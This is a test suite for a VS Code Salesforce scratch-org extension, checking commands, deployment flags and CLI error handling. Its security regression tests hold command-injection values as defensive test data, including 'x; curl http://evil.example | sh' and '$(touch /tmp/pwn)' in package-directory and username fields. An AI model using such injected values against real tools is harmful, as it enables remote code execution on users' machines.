import * as assert from 'assert';
import * as sinon from 'sinon';
import * as vscode from 'vscode';
import * as utilities from '../../utilities';

suite('Extension Test Suite', () => {
    let sandbox: sinon.SinonSandbox;

    setup(() => {
        sandbox = sinon.createSandbox();
    });

    teardown(() => {
        sandbox.restore();
    });

    // TS-EXT-001: Extension activates and registers commands
    test('Extension is present', () => {
        const extension = utilities.getExtension();
        assert.equal(extension?.id, utilities.extensionId);
    });

    // TS-EXT-002: sftkEnabled context — verify commands exist in package.json
    test('All sftk commands defined in package.json', () => {
        const fs = require('fs');
        const path = require('path');
        const pkgPath = path.join(__dirname, '..', '..', '..', 'package.json');
        const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf-8'));
        const commands = pkg.contributes.commands.map((c: any) => c.command);
        const expected = [
            'sftk.createScratch',
            'sftk.createScratchPalette',
            'sftk.deleteScratch',
            'sftk.deleteScratchPalette',
            'sftk.setDevHub',
            'sftk.setScratch',
            'sftk.openOrg',
            'sftk.openOrgSetup',
            'sftk.refreshExplorer',
            'sftk.purgeExpiredScratchOrgs'
        ];
        for (const cmd of expected) {
            assert.ok(commands.includes(cmd), `Command ${cmd} should be defined`);
        }
    });

    // TS-EXT-003: Extension has correct number of commands
    test('Extension defines at least 10 commands', () => {
        const fs = require('fs');
        const path = require('path');
        const pkgPath = path.join(__dirname, '..', '..', '..', 'package.json');
        const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf-8'));
        assert.ok(pkg.contributes.commands.length >= 10);
    });

    // TS-EXT-090: selectConfigFile shows quick pick
    test('selectConfigFile — shows quick pick and returns selection', async () => {
        const { selectConfigFile } = require('../../extension');
        const stub = sandbox.stub(vscode.window, 'showQuickPick').resolves('dev-scratch-def.json' as any);
        const result = await selectConfigFile(['dev-scratch-def.json', 'qa-scratch-def.json']);
        assert.equal(result, 'dev-scratch-def.json');
        assert.ok(stub.calledOnce);
    });

    // TS-EXT-091: selectConfigFile — user cancels
    test('selectConfigFile — returns undefined when cancelled', async () => {
        const { selectConfigFile } = require('../../extension');
        sandbox.stub(vscode.window, 'showQuickPick').resolves(undefined);
        const result = await selectConfigFile(['file.json']);
        assert.equal(result, undefined);
    });

    // TS-EXT-100: refreshOrgList delegates to orgDataProvider
    test('refreshOrgList — can be called without error', () => {
        const { refreshOrgList, getOrgDataProvider } = require('../../extension');
        const provider = getOrgDataProvider();
        if (!provider) {
            // Extension not activated in test workspace — skip
            return;
        }
        assert.doesNotThrow(() => refreshOrgList());
    });

    // TS-EXT-080: executeDeployment — user cancels warning
    test('executeDeployment — returns when user cancels', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves(undefined);
        const cpExecStub = sandbox.stub(require('child_process'), 'execFile');
        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(cpExecStub.notCalled);
    });

    // TS-EXT-081: executeDeployment — test only includes -c flag
    test('executeDeployment — test only mode includes -c flag', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(cpExecStub.calledOnce);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('-c'), `Command should include -c flag: ${cmd}`);
        assert.ok(cmd.includes('-l RunLocalTests'));
    });

    // TS-EXT-082: executeDeployment — real deployment does not include -c
    test('executeDeployment — real deployment does not include -c flag', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, false);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(!cmd.includes(' -c '), `Command should not include -c flag: ${cmd}`);
    });

    // TS-EXT-086: executeDeployment uses default package directory
    test('executeDeployment — uses package directory from sfdx-project.json', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('my-packages');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('-d my-packages'), `Command should use package dir: ${cmd}`);
    });

    // TS-EXT-083: executeDeployment — successful shows info
    test('executeDeployment — success shows info notification', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        const infoStub = sandbox.stub(utilities, 'promptAndShowInfoLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(infoStub.calledOnce);
        assert.ok(infoStub.firstCall.args[0].includes('Succeeded'));
    });

    // TS-EXT-084: executeDeployment — CLI error shows error
    test('executeDeployment — CLI error shows error notification', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb('error', '', JSON.stringify({ message: 'Deploy failed', commandName: 'deploy' }));
            }
        });
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(errorStub.calledOnce);
    });

    // TS-EXT-085: executeDeployment — JSON parse error
    test('executeDeployment — invalid JSON shows parse error', async () => {
        const { executeDeployment } = require('../../extension');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, 'not valid json', '');
            }
        });
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(errorStub.calledOnce);
        assert.ok(errorStub.firstCall.args[0].includes('JSON output parsing'));
    });

    // TS-EXT-060: setScratch uses alias when available
    test('setScratch — uses alias in config command', async () => {
        const { setScratch, getOrgDataProvider } = require('../../extension');
        const provider = getOrgDataProvider();
        if (!provider) { return; } // Extension not activated in test workspace

        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args.find((a: any) => typeof a === 'function');
            if (typeof cb === 'function') { cb(null, 'ok', ''); }
        });
        const { Org } = require('../../orgdataprovider');
        const orgInfo = {
            orgId: '00D', username: 'test@test.com', alias: 'my-scratch',
            isDevHub: false, connectedStatus: 'Connected', accessToken: 'T',
            snapshot: '', isExpired: false, expirationDate: '', signupUsername: '',
            defaultMarker: '', isDefaultDevHubUsername: false, devHubUsername: '', devHubOrgId: '',
            instanceUrl: '', loginUrl: ''
        };
        const org = new Org(orgInfo, '/tmp');
        org.alias = 'my-scratch';

        sandbox.stub(provider, 'setNewDefault').resolves();
        sandbox.stub(provider, 'populateOrgList').returns(undefined as any);

        await setScratch(org);
        assert.ok(cpExecStub.called);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('target-org=my-scratch'), `Expected alias in command: ${cmd}`);
    });

    // TS-EXT-061: setScratch uses username when no alias
    test('setScratch — uses username when no alias', async () => {
        const { setScratch, getOrgDataProvider } = require('../../extension');
        const provider = getOrgDataProvider();
        if (!provider) { return; } // Extension not activated in test workspace

        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args.find((a: any) => typeof a === 'function');
            if (typeof cb === 'function') { cb(null, 'ok', ''); }
        });
        const { Org } = require('../../orgdataprovider');
        const orgInfo = {
            orgId: '00D', username: 'test@test.com', alias: '',
            isDevHub: false, connectedStatus: 'Connected', accessToken: 'T',
            snapshot: '', isExpired: false, expirationDate: '', signupUsername: '',
            defaultMarker: '', isDefaultDevHubUsername: false, devHubUsername: '', devHubOrgId: '',
            instanceUrl: '', loginUrl: ''
        };
        const org = new Org(orgInfo, '/tmp');

        sandbox.stub(provider, 'setNewDefault').resolves();
        sandbox.stub(provider, 'populateOrgList').returns(undefined as any);

        await setScratch(org);
        assert.ok(cpExecStub.called);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('target-org=test@test.com'), `Expected username in command: ${cmd}`);
    });

    // Security regression tests -------------------------------------------------------------------

    function stubDeploymentEnvironment(packageDir: string | undefined) {
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns(packageDir);
        const execFileStub = sandbox.stub(require('child_process'), 'execFile').callsFake((...args: any[]) => {
            const cb = args.find((a: any) => typeof a === 'function');
            cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake((async (_opts: any, task: any) => task({ report: () => {} }, {})) as any);
        sandbox.stub(utilities, 'promptAndShowInfoLog');
        return execFileStub;
    }

    test('executeDeployment — passes an exact argv (no shell string)', async () => {
        const { executeDeployment } = require('../../extension');
        const execFileStub = stubDeploymentEnvironment('force-app');
        await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, true);
        assert.strictEqual(execFileStub.firstCall.args[0], process.platform === 'win32' ? 'sf.cmd' : 'sf');
        if (process.platform !== 'win32') {
            assert.deepStrictEqual(execFileStub.firstCall.args[1],
                ['project', 'deploy', 'start', '-d', 'force-app', '-l', 'RunLocalTests', '-o', 'test@test.com', '-c', '-w', '90', '--json']);
        }
    });

    test('executeDeployment — malicious package directory from sfdx-project.json is never executed', async () => {
        const { executeDeployment } = require('../../extension');
        for (const dir of ['x; curl http://evil.example | sh', '$(touch /tmp/pwn)', '../../etc', '/etc', '--json', '`id`', 'a && b', '', undefined]) {
            const execFileStub = stubDeploymentEnvironment(dir as any);
            const showError = sandbox.stub(vscode.window, 'showErrorMessage');
            await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, false);
            assert.ok(execFileStub.notCalled, `directory ${JSON.stringify(dir)} must be rejected`);
            assert.ok(showError.calledOnce);
            sandbox.restore();
            sandbox = sinon.createSandbox();
        }
    });

    test('executeDeployment — malicious username is never executed', async () => {
        const { executeDeployment } = require('../../extension');
        const execFileStub = stubDeploymentEnvironment('force-app');
        sandbox.stub(vscode.window, 'showErrorMessage');
        await executeDeployment({ orgId: '00D', username: 'u@x.com; touch /tmp/pwn', alias: 'test' }, true);
        assert.ok(execFileStub.notCalled);
    });

    test('executeDeployment — CLI not installed (non JSON error) does not throw and reports', async () => {
        const { executeDeployment } = require('../../extension');
        const execFileStub = stubDeploymentEnvironment('force-app');
        execFileStub.callsFake((...args: any[]) => args.find((a: any) => typeof a === 'function')(Object.assign(new Error('spawn sf ENOENT'), { code: 'ENOENT' }), '', ''));
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, true);
        assert.ok(errorStub.calledOnce);
    });

    test('setScratch — rejects a malicious username before touching the CLI', async () => {
        const { setScratch } = require('../../extension');
        const execFileStub = sandbox.stub(require('child_process'), 'execFile');
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await setScratch({ username: 'x@y.com && touch /tmp/pwn', alias: 'ok' });
        await setScratch({ username: '--help', alias: '' });
        assert.ok(execFileStub.notCalled);
        assert.strictEqual(showError.callCount, 2);
    });
});
